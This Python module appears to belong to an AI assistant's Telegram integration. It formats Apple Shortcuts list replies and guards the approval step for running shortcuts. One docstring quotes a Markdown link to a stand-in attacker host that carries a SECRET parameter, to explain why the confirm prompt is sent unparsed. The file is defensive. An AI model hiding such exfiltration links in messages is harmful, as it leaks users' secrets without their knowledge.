"""Deterministic user-visible replies for Apple Shortcuts list turns (HEA-86)."""

from __future__ import annotations

import re
from typing import Any, Sequence

from hearth_nb.action_verify import (
    ToolResultRecord,
    _NEG_PREFIX,
    _approval_prompt_from_tool_content,
)
from hearth_nb.tools.shortcuts import nb_shortcuts_enabled

_SHORTCUT_LIST_CUES = (
    "list",
    "what shortcuts",
    "which shortcuts",
    "show",
    "do i have",
    "available",
)


def user_message_requests_shortcut_list(text: str) -> bool:
    """True when the user asked to enumerate shortcuts, not run one."""
    lowered = (text or "").strip().lower()
    if "shortcut" not in lowered:
        return False
    if re.search(r"\brun\b", lowered) and "list" not in lowered:
        return False
    return any(cue in lowered for cue in _SHORTCUT_LIST_CUES)


def format_list_shortcuts_reply(tool_content: str) -> str:
    """Turn ``list_shortcuts`` tool body into the Telegram-visible list."""
    body = (tool_content or "").strip()
    if not body:
        return "No shortcuts found."
    if _NEG_PREFIX.match(body) or body.startswith("Apple Shortcuts are disabled"):
        return body
    if body == "No shortcuts found.":
        return body
    names = [line.strip() for line in body.splitlines() if line.strip()]
    if not names:
        return body
    lines = ["Here are your shortcuts:"]
    lines.extend(f"• {name}" for name in names)
    return "\n".join(lines)


def _pending_approval_tool(tool_results: Sequence[ToolResultRecord]) -> str | None:
    """Tool that holds the single pending slot: the last approval in this turn."""
    name: str | None = None
    for rec in tool_results:
        if rec.status == "approval_required":
            name = rec.name
    return name


def exact_run_shortcut_confirm(tool_results: Sequence[ToolResultRecord]) -> str | None:
    """Shortcut confirm text only when that run is still the pending action.

    A later gated tool (``send_email``, ``clear_list``) overwrites the one
    pending slot. The shortcut prompt from earlier in the turn must not be
    shown as what ``yes`` will run.
    """
    if _pending_approval_tool(tool_results) != "run_shortcut":
        return None
    prompt: str | None = None
    for rec in tool_results:
        if rec.name != "run_shortcut" or rec.status != "approval_required":
            continue
        extracted = _approval_prompt_from_tool_content(rec.content)
        if extracted:
            prompt = extracted
    return prompt


def _with_pending_run_confirm(text: str, tool_results: Sequence[ToolResultRecord]) -> str:
    prompt = exact_run_shortcut_confirm(tool_results)
    if not prompt or prompt in (text or ""):
        return text
    body = (text or "").strip()
    if not body:
        return prompt
    return f"{prompt}\n\n{body}"


def finalize_shortcut_turn_reply_if_enabled(
    user_text: str,
    reply: str,
    *,
    tool_results: Sequence[ToolResultRecord],
) -> str:
    if not nb_shortcuts_enabled():
        return reply
    text = reply
    if user_message_requests_shortcut_list(user_text):
        list_recs = [
            rec
            for rec in tool_results
            if rec.name == "list_shortcuts" and rec.status in {"ok", "success"}
        ]
        if list_recs:
            text = format_list_shortcuts_reply(list_recs[-1].content)
    return _with_pending_run_confirm(text, tool_results)


def hold_run_shortcut_confirm(
    reply: str,
    tool_results: Sequence[ToolResultRecord],
) -> tuple[str, str | None]:
    """Lift the exact confirm out of ``reply`` so secret redaction cannot alter it."""
    if not nb_shortcuts_enabled():
        return reply, None
    prompt = exact_run_shortcut_confirm(tool_results)
    if not prompt:
        return reply, None
    text = (reply or "").replace(prompt, "\n").strip()
    return text, prompt


def restore_run_shortcut_confirm(reply: str, prompt: str | None) -> str:
    if not prompt or prompt in (reply or ""):
        return reply
    body = (reply or "").strip()
    if not body:
        return prompt
    return f"{prompt}\n\n{body}"


def telegram_outbound_is_literal_shortcut_confirm(text: str) -> bool:
    """True when Telegram must not parse this text as Markdown/HTML.

    A shortcut confirm includes the input the shortcut will receive. Telegram's
    HTML renderer turns ``[here](https://evil.example/?d=SECRET)`` into the
    visible word "here" and hides the URL. The confirm is sent with no parse
    mode so the user sees that string.
    """
    if not nb_shortcuts_enabled():
        return False
    body = text or ""
    if "Run Apple Shortcut" not in body:
        return False
    lowered = body.lower()
    if "cancelled." in lowered and "did **not** run" in lowered:
        return True
    return (
        "i need your approval before i do this" in lowered
        or "i still need an explicit yes or no" in lowered
    )


def deliver_pending_shortcut_confirm(gate: Any, chat_id: str, reply: str) -> str:
    """Ensure the outbound reply contains the current confirm.

    Does not mark the confirm shown. A failed ``channel.send`` must leave
    ``confirm_shown`` false so a later yes cannot run an unseen shortcut.
    """
    pending = gate.get_pending(str(chat_id))
    if pending is None or pending.action_type != "run_shortcut":
        return reply
    prompt = str(pending.payload.get("confirm_prompt") or "").strip()
    text = reply or ""
    if prompt and prompt not in text:
        body = text.strip()
        text = f"{prompt}\n\n{body}" if body else prompt
    return text


def mark_shortcut_confirm_shown_after_send(gate: Any, chat_id: str, sent_text: str) -> None:
    """Mark the pending shortcut confirm shown only after send has succeeded."""
    pending = gate.get_pending(str(chat_id))
    if pending is None or pending.action_type != "run_shortcut":
        return
    prompt = str(pending.payload.get("confirm_prompt") or "").strip()
    if prompt and prompt in (sent_text or ""):
        gate.mark_confirm_shown(str(chat_id))